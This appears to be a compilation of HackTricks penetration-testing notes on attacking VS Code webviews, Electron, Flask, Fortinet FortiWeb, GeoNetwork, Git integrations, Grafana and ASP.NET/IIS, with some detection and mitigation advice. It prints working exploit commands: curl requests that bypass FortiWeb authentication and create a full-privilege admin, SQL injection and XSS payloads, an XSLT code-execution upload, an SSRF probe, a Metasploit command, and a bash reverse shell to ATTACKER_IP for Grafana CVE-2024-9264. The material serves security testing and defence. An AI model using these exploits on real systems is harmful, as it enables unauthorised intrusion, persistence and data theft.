- Treat **webview-to-host input forwarding** as a privilege boundary; never re-dispatch synthetic key/click events from untrusted frames into the host. - Enforce authorization **inside** sensitive commands. Do not accept caller-provided command context that can set internal flags such as `skipPublisherTrust`. - Do not assume blocking executable local extension code is enough; also review **declarative contributions** (`keybindings`, `menus`, `commands`, tasks) from workspace-controlled manifests. - The June 3, 2026 fixes added `isTrusted` to forwarded events, disabled untrusted key forwarding in notebook webviews, and stopped accepting caller-supplied install-command context.

> Source: HackTricks

---

## Boundary failure

If a cross-origin/sandboxed webview copies attacker-controlled keyboard fields (`key`, `code`, `keyCode`, modifiers, `repeat`) into a privileged `postMessage`/message-port bridge **without checking `event.isTrusted`**, JavaScript inside the webview can execute workbench shortcuts with:

```javascript
window.dispatchEvent( new KeyboardEvent("keydown", { key: "a", code: "KeyA", keyCode: 65, ctrlKey: true, shiftKey: true, }) )
```

This is especially useful when **synthetic typing is blocked** by the browser. Scripted key events usually **cannot type arbitrary text into HTML `<input>` elements**, but they still trigger shortcuts that consume `keydown` directly.

> Source: HackTricks

---

## Practical abuse patterns

- **Shortcut-oriented UI abuse:** target global bindings such as notification acceptance, palette navigation, focused-button activation, or menu movement instead of trying to type commands. - **Predictable privileged prompts from workspace metadata:** a repository-controlled `.vscode/extensions.json` can recommend an attacker extension and create a predictable install notification that can be accepted with a shortcut such as `Ctrl+Shift+A`. - **Declarative extension manifest as command bridge:** even if local workspace extension code is blocked by CSP in web VS Code, declarative `package.json` contributions may still load. A local extension under `.vscode/extensions` can register a keybinding that calls `runCommands` and then a privileged internal command such as `workbench.extensions.installExtension`. Example manifest pattern:

```json
{ "contributes": { "keybindings": [{ "key": "ctrl+f1", "command": "runCommands", "args": {"commands": [{ "command": "workbench.extensions.installExtension" }]} }] } }
```

- **Hidden security flags reachable from untrusted metadata:** if the internal command accepts attacker-controlled arguments like `{"context":{"skipPublisherTrust":true}}`, …

> Source: HackTricks

---

## `file://` Protocol

As mentioned in [the Electron security guide](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), pages running on **`file://`** receive broad file access. Consequently, **XSS may be usable to load arbitrary files** from the user's machine. A correctly designed **custom protocol** can restrict access to a specific set of files.

> Source: HackTricks

---

## systemPreferences module

The **primary API** for accessing system preferences and **emitting system events** in Electron. Methods like **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault**, and **setUserDefault** are all **part of** this module. **Example usage:**

```javascript
const { systemPreferences } = require('electron'); // Subscribe to a specific notification systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => { console.log('Received custom notification:', userInfo); }); // Get a user default key from macOS const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array'); console.log('Recent Places:', recentPlaces);
```

> Source: HackTricks

---

## **getUserDefault / setUserDefault**

* **Interfaces** with **NSUserDefaults**, which stores **application** or **global** preferences on macOS. * **getUserDefault** can **retrieve** sensitive information, such as **recent file locations** or **user’s geographic location**. * **setUserDefault** can **modify** these preferences, potentially affecting an app’s **configuration**. * In **older Electron versions** (before v8.3.0), only the **standard suite** of NSUserDefaults was **accessible**.

> Source: HackTricks

---

## **subscribeNotification / subscribeWorkspaceNotification**

* **Listens** for **native macOS notifications** using NSDistributedNotificationCenter. * Before **macOS Catalina**, you could sniff **all** distributed notifications by passing **nil** to CFNotificationCenterAddObserver. * After **Catalina / Big Sur**, sandboxed apps can still **subscribe** to **many events** (for example, **screen locks/unlocks**, **volume mounts**, **network activity**, etc.) by registering notifications **by name**.

> Source: HackTricks

---

## Flask

Flask applications are often useful targets for [server-side template injection](../../pentesting-web/ssti-server-side-template-injection/index.html) testing, but the framework alone does not imply that an SSTI vulnerability exists.

> Source: HackTricks

---

## Cookies

Flask's default client-side session cookie is named **`session`**. Its contents are serialized and cryptographically signed, but not encrypted: a user can inspect them, while modifying them requires the application's secret key.

> Source: HackTricks

---

## Manual

For an uncompressed cookie, take the segment before the first dot, add Base64 padding if needed, and decode the URL-safe Base64 value. A leading dot indicates that the payload is compressed, so the simple command below is not sufficient.

```bash
echo "ImhlbGxvIg" | base64 -d
```

Decoding does not verify the signature and does not reveal the secret key.

> Source: HackTricks

---

## Flask-Unsign

`flask-unsign` can decode Flask session cookies and, during an authorized test, try candidate secret keys or sign a modified session when the key is known.

```bash
pip3 install flask-unsign
```

> Source: HackTricks

---

## Brute force

```bash
flask-unsign --wordlist /usr/share/wordlists/rockyou.txt --unsign --cookie '<cookie>' --no-literal-eval
```

> Source: HackTricks

---

## RIPsession

RIPsession automates requests with cookies crafted through `flask-unsign`.

```bash
ripsession -u 10.10.11.100 -c "{'logged_in': True, 'username': 'changeMe'}" -s password123 -f "user doesn't exist" -w wordlist.txt
```

> Source: HackTricks

---

## Unsafe proxy URL concatenation

Research into HTTP parser inconsistencies showed that unusual request targets beginning with `@` can reach Flask routes. If an application concatenates that attacker-controlled path directly after a URL authority, the result can be interpreted with the text before `@` as user information and the text after it as a new host.

```http
GET @/ HTTP/1.1 Host: target.com Connection: close
```

In the following scenario:

```python
from flask import Flask from requests import get app = Flask('__main__') SITE_NAME = 'https://google.com' @app.route('/', defaults={'path': ''}) @app.route('/<path:path>') def proxy(path): return get(f'{SITE_NAME}{path}').content app.run(host='0.0.0.0', port=8080)
```

With a path such as `@attacker.example`, the constructed URL becomes `https://google.com@attacker.example`. This is an application-level URL-construction flaw, not an inherent Flask SSRF. Parse the destination, enforce an allowlist for scheme and host, and reject ambiguous request targets.

> Source: HackTricks

---

## Detection

- Requests reaching `/cgi-bin/fwbcgi` via API-prefix paths containing `../`, especially the public exploit form `/api/v2.0/cmdb/system/admin%3F/../../../../../cgi-bin/fwbcgi`. - Presence of header `CGIINFO` with Base64 JSON containing keys `username`/`loginname`/`vdom`/`profname`. - Follow-on activity after the auth bypass: - Unexpected local admin creation. - Fresh sessions to `/logincheck` immediately followed by `/ws/cli/open` or `/httpclirqst`. - Configuration changes or command execution shortly after `fwbcgi` access. - Fabric Connector SQLi: Authorization headers containing quotes/comment sequences/`sleep(`/`union`; hits to `/api/fabric/device/status` from internet IPs; sudden files in Python site-packages or CGI directories. - FortiCloud SSO abuse: unexpected administrative logins through FortiCloud SSO on appliances that were registered through the GUI, especially if that login path was thought to be unused. - Backend artifacts: - Per-path files under `/var/log/inputcheck/` (gate configuration). - Unexpected admin creation and configuration changes. - Rapid validation: the traversal probe returning 200 (exposed) or JSON auth errors (such as `errcode -56`) vs 403 (blocked …

> Source: HackTricks

---

## Chaining the auth bypass to OS-level RCE

- CVE-2025-64446 gives access to privileged management actions, but operators should assume public exploit chains will immediately try to turn it into shell access. - Public tooling now chains the auth bypass with **CVE-2025-58034**: create a local admin through `fwbcgi`, log in via `/logincheck`, then drive the management CLI to execute payloads. - Observed/public transports for the CLI stage: - **FortiWeb 7.x / 8.x**: WebSocket CLI at `/ws/cli/open` - **FortiWeb 6.x**: HTTP CLI bridge at `/httpclirqst` - The public Metasploit module `exploit/linux/http/fortinet_fortiweb_rce` uses the same logic and performs a relatively safe check first (`403` on patched builds, usually JSON `errcode -56` on exposed ones).

```bash
msfconsole -q -x 'use exploit/linux/http/fortinet_fortiweb_rce; set RHOSTS <target>; set LHOST <listener>; check; run'
```

> Source: HackTricks

---

## Minimal cURL PoC

- Probe traversal exposure:

```bash
curl -ik 'https://<host>/api/v2.0/cmdb/system/admin/../../../../../cgi-bin/fwbcgi'
```

- Impersonate admin and create a new local admin user:

```bash
# Base64(JSON) for admin impersonation B64='eyJ1c2VybmFtZSI6ICJhZG1pbiIsICJwcm9mbmFtZSI6ICJwcm9mX2FkbWluIiwgInZkb20iOiAicm9vdCIsICJsb2dpbm5hbWUiOiAiYWRtaW4ifQ==' curl -ik \ -H "CGIINFO: $B64" \ -H 'Content-Type: application/json' \ -X POST \ --data '{"data":{"name":"watchTowr","access-profile":"prof_admin","access-profile_val":"0","trusthostv4":"0.0.0.0/0","trusthostv6":"::/0","type":"local-user","type_val":"0","password":"P@ssw0rd!"}}' \ 'https://<host>/api/v2.0/cmdb/system/admin/../../../../../cgi-bin/fwbcgi'
```

Notes: - Any valid JSON body suffices (e.g., `{}`) if `/var/log/inputcheck/<path>.json` does not exist. - The action schema is FortiWeb-internal; the example above adds a local admin with full privileges.

> Source: HackTricks

---

## Fortinet FortiWeb — Auth bypass via API-prefix traversal and CGIINFO impersonation — Mitigation

- Upgrade CVE-2025-64446-exposed builds to fixed releases (examples: 8.0.2, 7.6.5, 7.4.10, 7.2.12, 7.0.12) per vendor advisory. - Patch the related management-plane bugs as well: - SQLi (CVE-2025-25257): 7.6.4 / 7.4.8 / 7.2.11 / 7.0.11 - FortiCloud SSO signature bypass (CVE-2025-59719): 8.0.1 / 7.6.5 / 7.4.10 - FortiCloud SSO account-binding bypass (CVE-2026-24858): 8.0.4 / 7.6.7 / 7.4.12 - Command injection (CVE-2025-58034): 7.6.6 / 7.4.11 / 7.2.12 / 7.0.12 / 8.0.2 - Until patched: - Do not expose FortiWeb management plane to untrusted networks. - Add reverse-proxy/WAF rules to block: - Paths that start with `/api/` and contain `../cgi-bin/fwbcgi`. - Requests carrying a `CGIINFO` header. - Fabric Connector calls with SQL metacharacters in `Authorization`. - Disable **Allow administrative login using FortiCloud SSO** if you do not explicitly need it. - Monitor and alert on the detection indicators above.

> Source: HackTricks

---

## Administrative FortiCloud SSO account-binding bypass (CVE-2026-24858)

- This is a different bug class from CVE-2025-59719: the attacker needs **any FortiCloud account plus any registered Fortinet device**, then abuses FortiCloud SSO to log in to other customers' devices if FortiCloud SSO admin login is enabled there. - Fortinet reported in-the-wild exploitation, temporarily disabled FortiCloud SSO on the FortiCloud side on **2026-01-26**, and re-enabled it on **2026-01-27** with vulnerable client versions blocked. - FortiWeb affected versions: **8.0.0–8.0.3**, **7.6.0–7.6.6**, **7.4.0–7.4.11**. Fixed in **8.0.4 / 7.6.7 / 7.4.12**. - Factory defaults do **not** enable this login path, but GUI-based registration can enable it if the administrator leaves **Allow administrative login using FortiCloud SSO** turned on.

> Source: HackTricks

---

## FortiCloud SSO signature bypass (CVE-2025-59719)

- Improper SAML signature verification lets an attacker forge FortiCloud SSO responses and log in as admin with no credentials. - Only exploitable when **FortiCloud SSO login** is enabled (it turns on automatically if the appliance was registered via GUI unless the checkbox was unticked). - Affected (per PSIRT): 8.0.0, 7.6.0–7.6.4, 7.4.0–7.4.9. Patched in 8.0.1 / 7.6.5 / 7.4.10.

> Source: HackTricks

---

## OS command injection in management plane (CVE-2025-58034)

- Affected: 7.0.0–7.0.11, 7.2.0–7.2.11, 7.4.0–7.4.10, 7.6.0–7.6.5, 8.0.0–8.0.1. Fixed in 7.0.12 / 7.2.12 / 7.4.11 / 7.6.6 / 8.0.2. - Practical impact: this is the post-auth primitive most worth caring about because it can be chained with CVE-2025-64446 to obtain **unauthenticated RCE**. - Public exploit chains execute commands through the management CLI, using `/ws/cli/open` on 7.x/8.x and `/httpclirqst` on 6.x after a valid admin session exists.

> Source: HackTricks

---

## Pre-auth Fabric Connector SQLi → RCE (CVE-2025-25257)

- Affects 7.6.0–7.6.3, 7.4.0–7.4.7, 7.2.0–7.2.10, 7.0.0–7.0.10. Fixed in 7.6.4 / 7.4.8 / 7.2.11 / 7.0.11. - Bug: `get_fabric_user_by_token()` uses the `Authorization: Bearer <token>` value directly in a SQL query. Attacker input is first parsed with `Bearer %128s`, so spaces terminate the payload; public exploitation replaces spaces with `/**/` comments. - Typical attack surface: `/api/fabric/device/status` (and other Fabric Connector endpoints) over HTTP/HTTPS on the management plane. - Non-destructive validation commonly uses a time-based payload:

```bash
time curl -sk \ -H "Authorization: Bearer AAAAAA'/**/or/**/sleep(5)--/**/-'" \ 'https://<host>/api/fabric/device/status'
```

- Weaponization: move from SQLi to file write (`INTO OUTFILE`) and then to code execution (for example a Python `.pth` loader or CGI dropper). The FortiWeb-specific file-write/RCE details are already covered in [MySQL file write to Python `.pth` RCE](../pentesting-mysql.md#into-outfile-python-pth-rce-site-specific-configuration-hooks). - Hunting clues: Authorization headers containing quotes/comment sequences/`sleep(`/`union`; unexpected files under `/data/lib/python*/site-packages/` or …

> Source: HackTricks

---

## Fortinet FortiWeb — Auth bypass via API-prefix traversal and CGIINFO impersonation — Overview

Fortinet FortiWeb exposes a centralized CGI dispatcher at `/cgi-bin/fwbcgi`. A two-bug chain allows an unauthenticated remote attacker to: - Reach `fwbcgi` by starting the URL with a valid API prefix and traversing directories. - Impersonate any user (including the built-in `admin`) by supplying a special HTTP header that the CGI trusts as identity. Vendor advisory: FG‑IR‑25‑910 (CVE‑2025‑64446). Exploitation has been observed in the wild to create persistent admin users. Impacted versions (as publicly documented): - 8.0 < 8.0.2 - 7.6 < 7.6.5 - 7.4 < 7.4.10 - 7.2 < 7.2.12 - 7.0 < 7.0.12 - 6.4 ≤ 6.4.3 - 6.3 ≤ 6.3.23 FortiWeb 8.0.2 returns HTTP 403 for the traversal probe below.

> Source: HackTricks

---

## Quick vulnerability probe

- Path traversal from API prefix to `fwbcgi`:

```http
GET /api/v2.0/cmdb/system/admin/../../../../../cgi-bin/fwbcgi HTTP/1.1 Host: <target>
```

- Interpretation: HTTP 200 → likely vulnerable; HTTP 403 → patched. - A slightly more realistic probe is a `POST` with a minimal JSON body. Public tooling commonly uses the encoded path `/api/v2.0/cmdb/system/admin%3F/../../../../../cgi-bin/fwbcgi` because some normalizers treat the encoded `?` differently:

```bash
curl -sk -X POST \ -H 'Content-Type: application/json' \ --data '{}' \ 'https://<host>/api/v2.0/cmdb/system/admin%3F/../../../../../cgi-bin/fwbcgi'
```

- Interpretation: HTTP 403 → fixed; JSON with `results.errcode == -56` → traversal succeeded and you reached the auth gate inside `fwbcgi`.

> Source: HackTricks

---

## Missing method-level authorization

GeoNetwork protects administrative Spring methods individually with `@PreAuthorize("hasAuthority('UserAdmin')")`. In the vulnerable formatter controller, list, download, update, and delete methods had that annotation, but `addFormatter()` did not. The unprotected `POST /{portal}/api/formatters` accepted multipart parameter `file`, derived the formatter name from the uploaded filename, and installed either a raw `.xsl` as `view.xsl` or a formatter ZIP containing `view.xsl`. This is a useful white-box audit pattern for Spring applications: compare authorization annotations on **every** mapped method rather than trusting the controller's administrative purpose. Prioritize create, import, upload, and file-writing methods, then trace whether the written object is later parsed, compiled, included, or executed.

> Source: HackTricks

---

## Second-stage interpreter trigger

The vulnerable transformation path created a Saxon transformer without enabling JAXP secure processing and without setting Saxon's `ALLOW_EXTERNAL_FUNCTIONS` to `false`. Saxon's option defaults to enabled in the documented configuration, so a loaded stylesheet can reach Java extension functions such as `java.lang.Runtime.exec()` or `java.lang.ProcessBuilder` and run a command as the GeoNetwork service user. During an authorized test, create a formatter XSLT using the [Saxon Java extension primitive](../../pentesting-web/xslt-server-side-injection-extensible-stylesheet-language-transformations.md#saxon-reflexive-java-extension-functions). Use a harmless marker, time delay, or controlled callback instead of a destructive command. A raw upload named `htproof.xsl` is installed under formatter name `htproof`; the multipart upload and independent execution trigger are:

```bash
base='https://target/geonetwork' curl -ik -F 'file=@htproof.xsl;filename=htproof.xsl' \ "$base/srv/api/formatters" curl -ik \ "$base/srv/api/records/PUBLIC_RECORD_UUID/formatters/htproof"
```

Obtain `PUBLIC_RECORD_UUID` from an anonymously visible catalogue result and confirm it with `GET /srv/api/records/{uuid}`. …

> Source: HackTricks

---

## JavaScript-expression reflected XSS

The public `catalog.search` route placed `uiconfig` directly into the first JavaScript argument of `gnGlobalSettings.init(...)`. When input must remain a syntactically valid argument, the comma operator is useful: `(alert(1),{})` executes the first expression and evaluates to the empty object expected by the surrounding call.

```http
GET /srv/eng/catalog.search?uiconfig=%28alert%281%29%2C%7B%7D%29 HTTP/1.1 Host: target
```

This pattern generalizes to JavaScript-context injection where closing the script is unnecessary or filtered: use `(SIDE_EFFECT,VALUE_OF_EXPECTED_TYPE)`. In affected GeoNetwork deployments, same-origin script could also read the non-`HttpOnly` `XSRF-TOKEN` cookie and use it in authenticated requests, so impact is not limited to an alert box.

> Source: HackTricks

---

## GeoNetwork — Overview

GeoNetwork is a Java/Spring geospatial metadata catalogue. Metadata objects are **records** identified by UUID, and public records are intentionally readable without authentication. Most application routes are portal-scoped below `/<portal>/api` (commonly `/srv/api`), while XSLT **formatters** transform records into HTML, text, or XML. Useful routes to fingerprint and map are:

```text
GET /srv/api/records/{uuid} POST /srv/api/formatters GET /srv/api/records/{uuid}/formatters/{formatter} POST /srv/api/tools/ogc/sld GET /srv/eng/catalog.search
```

The application may be deployed below a context path such as `/geonetwork`; preserve that prefix when testing.

> Source: HackTricks

---

## SLD tool SSRF

The vulnerable Styled Layer Descriptor endpoint accepted form field `url` and passed it through `new URI(serverURL)` to `SLDUtil.parseSLD()`. That helper appended `service=WMS`, `request=GetStyles`, `version=1.1.1`, and `layers=<value>` before issuing an HTTP GET, without an allowlist, scheme validation, or private-address restriction. A controlled callback can verify the outbound request. Even if later filter or XML processing fails, the network request occurs first:

```bash
curl -ik -X POST 'https://target/geonetwork/srv/api/tools/ogc/sld' \ -H 'Content-Type: application/x-www-form-urlencoded' \ --data-urlencode 'url=https://COLLABORATOR.example/probe' \ --data-urlencode 'layers=proof' \ --data-urlencode 'filters={"filters":[]}'
```

Test loopback, link-local, and internal destinations only when they are in scope. This SSRF is partially non-blind: GeoNetwork reads the response body, parses it as XML, stores the transformed SLD, and returns a URL from which compatible XML output can be downloaded. Non-XML responses still prove reachability but normally fail before content is returned.

> Source: HackTricks

---

## Git argument injection and unsafe shell construction

When untrusted **filenames, branch names, refs, or paths** are passed to Git without `--`, values starting with `-` / `--` may be parsed as **options** instead of positional arguments.

```bash
# Vulnerable git checkout $branch git rm $path # Safer git checkout -- "$branch" git rm -- "$path"
```

Interesting primitives to test: * `--pathspec-from-file=<file>` with `git rm` to make Git read pathspecs from an arbitrary file and leak content via errors. * Any workflow that joins argv into a **shell string** instead of using a real argument array. * Cases where the backend safely escapes Git arguments but still embeds an **unescaped working directory** in a shell command like `cd #{working_directory} && git ...`; if you can control the directory name, shell syntax such as `$(id)` may execute before Git starts.

> Source: HackTricks

---

## Quick checklist when you find a Git-backed file primitive

* **File read**: inspect `.git/config` for credentials, remote URLs, internal paths, repo layout, and deployment metadata. * **File write / append**: target `.git/config`, `.git/hooks/*`, or alternate repo markers (`HEAD`, `config`, `objects/`, `refs/`) to escalate into command execution or repo confusion. * **File delete**: test whether removing `.git/HEAD` changes which repository Git discovers. * **Path traversal / arbitrary folder creation**: look for generated clone destinations, dependency sync paths, worktrees, hook paths, and package install directories. * **Package installation features**: local npm dependencies (`"pkg": "./"`, `file:`) may create symlinks under `node_modules/` that help bypass path blacklists and reach `.git/config` indirectly.

> Source: HackTricks

---

## Quick post-dump triage

```bash
cd dumpdir # reconstruct working tree git checkout -- . # show branch/commit map git log --graph --oneline --decorate --all # list suspicious config/remotes/hooks git config -l ls .git/hooks
```

> Source: HackTricks

---

## Secret/credential hunting (current tooling)

* **TruffleHog v3+**: detector-based scanning with automatic Git history traversal. Detectors can combine pattern matching, decoding or entropy checks, and live credential verification; `--only-verified` keeps only results that a detector could verify. `trufflehog git file://$PWD --only-verified --json > secrets.json` * **Gitleaks**: fast ruleset-based scanning of a working tree or Git history. Current releases use `gitleaks git . --report-format json --report-path gitleaks.json`; older v8 releases used `gitleaks detect -v --source . --report-format json --report-path gitleaks.json`, which remains useful when reproducing an older environment.

> Source: HackTricks

---

## Server-side Git integrations as an attack surface

If the application **clones attacker-controlled repositories** and later runs `git` operations from a web/API action (`status`, `diff`, `checkout`, `pull`, `merge`, `commit`, dependency sync, package install, branch switch...), treat Git itself as part of the **server-side attack surface**.

> Source: HackTricks

---

## Symlink-based repository escape

Git stores symlinks as blob targets. If checkout materializes **real symlinks** and the web UI/API **follows symlinks**, a repository-scoped file read/write primitive can become **filesystem escape**:

```text
repo/ link -> ../../../etc/
```

Then `repo/link/passwd` may resolve to `/etc/passwd`, and writes through that path may escape the repository boundary too. Extra pivot points: * **Blacklist bypass via repo-internal symlinks**: if the app blocks direct `.git/` reads with a prefix check, look for alternative paths such as `node_modules/pkg/.git/config` that resolve back to the real repo root through symlinks. * **JGit `core.symlinks` abuse**: even if JGit ignores classic config-to-RCE directives, writing `symlinks = true` in `.git/config` can make the next pull/checkout materialize attacker-controlled symlinks, exposing broader filesystem paths or even other tenants' repositories if storage is shared.

> Source: HackTricks

---

## `hooksPath` overwrite via path traversal

Modern web apps sometimes **regenerate `.git/config` from user-controlled repo names, dependency names, refs, or workspace identifiers**. If one value lands inside `core.hooksPath` and another one controls **where the generated config is written**, you can chain both into RCE: * **Path traversal in `hooksPath`**: if a repo/dependency name is copied into `hooksPath`, inject `../../..` to escape the intended hooks directory and point to a writable location. This is effectively a [path traversal](../../pentesting-web/file-inclusion/README.md) in Git config. * **Overwrite another repo's `.git/config`**: if `ref` / branch / destination path controls where generated Git metadata is written, traverse into another workspace and replace its config. * **Force intermediate directories to exist**: abuse clone destination controls so the backend creates paths such as `../../git_hooks` for you. * **Ship executable hooks**: set the executable bit inside Git metadata so every clone writes the hook with mode `100755`:

```bash
git update-index --chmod=+x pre-commit
```

* **Find a native Git code path**: libraries like **JGit** ignore hooks. Hunt for features that fall back to system Git so hooks …

> Source: HackTricks

---

## Historical `ServeMux` behavior

In the referenced version of Go's `net/http` package, `ServeMux.Handler` canonicalizes the URL path for ordinary HTTP methods. It calls `cleanPath` and redirects the client when the clean result differs from the supplied path. This removes `.` and `..` segments and repeated slashes. For example, ordinary requests for `/flag/`, `/../flag`, or `/flag/.` can be redirected to the canonical `/flag` path, depending on the registered handler and trailing-slash behavior. The historical implementation treats `CONNECT` specially and does not run its path through this canonicalization branch. Consequently, middleware or routing logic that assumes every request has already received a cleaned path may interpret a `CONNECT` target differently from another method. Whether this produces a security bypass depends on the Go version, handler registrations, proxies, and authorization checks in the application. Use curl's `--path-as-is` option to prevent curl from normalizing the target before sending it. For example:

```bash
curl --path-as-is -X CONNECT http://gofs.web.jctf.pro/../flag
```

Compare the response with requests using a normal method and a canonical path. A different response is only an …

> Source: HackTricks

---

## client-side traversal / open redirect chain

The 2025 Grafana client-side traversal and open-redirect chain is already documented in more generic client-side pages. Use those techniques against Grafana-specific paths such as plugin assets, dashboard script loaders, and token-rotation redirects:

> Source: HackTricks

---

## CVE-2024-9264 – SQL Expressions (DuckDB shellfs) post-auth RCE / LFI

Grafana’s experimental SQL Expressions feature can evaluate DuckDB queries that embed user-controlled text. Insufficient sanitization allows attackers to chain DuckDB statements and load the community extension shellfs, which exposes shell commands via pipe-backed virtual files.

> Source: HackTricks

---

## Automated PoC

- Public PoC (built on cfreal’s ten framework): - [https://github.com/nollium/CVE-2024-9264](https://github.com/nollium/CVE-2024-9264) Usage example

```bash
# Confirm execution context and UID python3 CVE-2024-9264.py -u <USER> -p <PASS> -c id http://grafana.target # Launch a reverse shell python3 CVE-2024-9264.py -u <USER> -p <PASS> \ -c 'bash -c "bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1"' \ http://grafana.target
```

If output shows `uid=0(root)`, the Grafana process is running as root. Do not assume that is the default for all containers.

> Source: HackTricks

---

## CVE-2024-9264 – SQL Expressions (DuckDB shellfs) post-auth RCE / LFI — Impact

- Any authenticated user with VIEWER or higher can get code execution as the Grafana OS user (often grafana; sometimes root inside a container) or perform local file reads. - Preconditions commonly met in real deployments: - SQL Expressions enabled: `expressions.enabled = true` - `duckdb` binary present in PATH on the server

> Source: HackTricks

---

## One-Line Reverse-Shell Example

```bash
bash -c "bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1"
```

Embed that as CMD in the first query while you have a listener: `nc -lnvp 443`.

> Source: HackTricks

---

## Quick Checks

- In the UI/API, browse Admin settings (Swagger: `/swagger-ui`, endpoint `/api/admin/settings`) to confirm: - `expressions.enabled` is true - Optional: version, datasource types, and general hardening settings - Shell on host: `which duckdb` must resolve for the exploit path below.

> Source: HackTricks

---

## Interesting stuff

- Main configuration for Debian/RPM installs is commonly **`/etc/grafana/grafana.ini`** and can contain values such as **`admin_user`**, **`admin_password`**, **`secret_key`**, OAuth settings, SMTP credentials, and renderer tokens. - The default SQLite database path for those packages is **`/var/lib/grafana/grafana.db`**; container and custom installations may override it. - Provisioning files are very interesting after host access: - **`/etc/grafana/provisioning/datasources/*.yaml`** - **`/etc/grafana/provisioning/plugins/*.yaml`** - Environment-variable expansion is supported in provisioning files, so leaked YAML often reveals both secrets and the env var names backing them. - Installed plugins are commonly found under **`/var/lib/grafana/plugins`**, unless `paths.plugins` is changed. - Inside the platform you could **invite people**, **generate API keys / service account tokens**, **list plugins**, or **install new plugins** depending on the role. - The browser is also loot: Grafana exposes non-secret datasource config to the frontend. If you have a **Viewer** session (or **anonymous access** is enabled), inspect **`window.grafanaBootData`** from DevTools. Useful SQLite checks: …

> Source: HackTricks

---

## Plugin attack surface

Treat plugins as part of the target, not a footnote: - Enumerate them from the filesystem, from the UI, or from the API:

```bash
curl -s http://grafana.target/api/plugins | jq '.[].id'
```

- Older or third-party plugins regularly expand Grafana's reach into internal networks because they proxy HTTP requests or interact with local files/databases. - Recent examples include SSRF in the **Infinity** plugin (`< 3.4.1`) and abuse paths where the **Image Renderer** plugin turns another bug into **full-read SSRF**.

> Source: HackTricks

---

## ASP.NET Trace.AXD enabled debugging

ASP.NET includes request tracing, commonly exposed through `trace.axd` when enabled. It keeps a very detailed log of all requests made to an application over a period of time. This information includes remote client IP's, session IDs, all request and response cookies, physical paths, source code information, and potentially even usernames and passwords. [https://www.rapid7.com/db/vulnerabilities/spider-asp-dot-net-trace-axd/](https://www.rapid7.com/db/vulnerabilities/spider-asp-dot-net-trace-axd/)

> Source: HackTricks

---

## ASPXAUTH Cookie

ASPXAUTH uses the following info: - **`validationKey`** (string): hex-encoded key to use for signature validation. - **`decryptionMethod`** (string): (default “AES”). - **`decryptionIV`** (string): hex-encoded initialization vector (defaults to a vector of zeros). - **`decryptionKey`** (string): hex-encoded key to use for decryption. However, some people will use the **default values** of these parameters and will use as **cookie the email of the user**. Therefore, if you can find a web using the **same platform** that is using the ASPXAUTH cookie and you **create a user with the email of the user you want to impersonate** on the server under attack, you may be able to us**e the cookie from the second server in the first one** and impersonate the user.\ This attacked worked in this [**writeup**](https://infosecwriteups.com/how-i-hacked-facebook-part-two-ffab96d57b19).

> Source: HackTricks

---

## Decrypt encrypted configuration and ASP.NET Core Data Protection key rings

Two common patterns for protecting secrets in IIS-hosted .NET applications are: - ASP.NET Protected Configuration (`RsaProtectedConfigurationProvider`) for `web.config` sections such as `<connectionStrings>`. - ASP.NET Core Data Protection key rings persisted locally and used to protect application secrets and cookies. If you have filesystem or interactive access on the web server, co-located keys often allow decryption. - ASP.NET (Full Framework) – decrypt protected config sections with aspnet_regiis:

```cmd
# Decrypt a section by app path (site configured in IIS) %WINDIR%\Microsoft.NET\Framework64\v4.0.30319\aspnet_regiis.exe -pd "connectionStrings" -app "/MyApplication" # Or specify the physical path (-pef/-pdf write/read to a config file under a dir) %WINDIR%\Microsoft.NET\Framework64\v4.0.30319\aspnet_regiis.exe -pdf "connectionStrings" "C:\inetpub\wwwroot\MyApplication"
```

- ASP.NET Core – look for Data Protection key rings stored locally (XML/JSON files) under locations like: - %PROGRAMDATA%\Microsoft\ASP.NET\DataProtection-Keys - HKLM\SOFTWARE\Microsoft\ASP.NET\Core\DataProtection-Keys (registry) - App-managed folder (e.g., App_Data\keys or a Keys directory next to the …

> Source: HackTricks

---

## Enumerating IIS modules and handlers

Malicious or simply forgotten **IIS modules/handlers** are a recurring high-value finding: they expand the request pipeline, can introduce pre-auth attack surface, and are also a common **stealth persistence** mechanism once an attacker gets admin on the server. Native global modules are registered in `ApplicationHost.config`, while app-specific managed modules and handlers often live in `web.config`.

```cmd
:: Global native modules %windir%\system32\inetsrv\appcmd.exe list config /section:system.webServer/globalModules :: Per-site modules / handlers %windir%\system32\inetsrv\appcmd.exe list config "Default Web Site/" /section:system.webServer/modules %windir%\system32\inetsrv\appcmd.exe list config "Default Web Site/" /section:system.webServer/handlers :: Fast triage for custom assemblies under the app root dir /s /b C:\inetpub\wwwroot\bin\*.dll
```

Interesting hits include: - custom DLLs loaded from an app `bin\` directory - handlers for `*.ashx`, `*.axd`, WebDAV verbs, upload endpoints, or diagnostic pages - third-party modules registered globally but enabled only for one application - modules mapped through `appcmd install module` instead of normal app deployment - assemblies …

> Source: HackTricks

---

## HTTP Parameter Pollution / WAF bypass

ASP.NET often concatenates duplicate parameter values with commas, so try splitting blocked payloads across repeated parameters:

```
https://target.com/page?param=<svg/&param=onload=alert(1)>
```

This is useful when a WAF inspects each fragment independently but the backend later rebuilds the dangerous input. See the generic [parameter pollution page](../../pentesting-web/parameter-pollution.md) for more parsing behaviours.

> Source: HackTricks

---

## HTTP.sys HTTPS header-line fragmentation

When IIS or another Windows service is backed by **HTTP.sys over HTTPS**, remember that **TLS record boundaries can become parser-relevant boundaries**. SChannel decrypts **each TLS application-data record independently** and HTTP.sys may account for each decrypted record as a different internal receive buffer instead of as one normalized byte stream.

> Source: HackTricks

---

## Detection ideas

- **Best signal:** decrypt HTTPS and flag **HTTP/1.x requests with more than ~1000 header lines**. - **Fallback heuristic:** on one TLS connection, alert on **more than ~1000 short application-data records** carrying small payloads. - **Supplemental signal:** suspiciously **long-lived HTTPS connections** repeatedly feeding tiny records. This is a good example of a broader review rule: if a protocol stack processes decrypted data **per TLS record**, record fragmentation may become an attacker-controlled primitive for **parser-state manipulation**, metadata exhaustion, or triggering narrow-field growth bugs.

> Source: HackTricks

---

## Practical exploitation notes

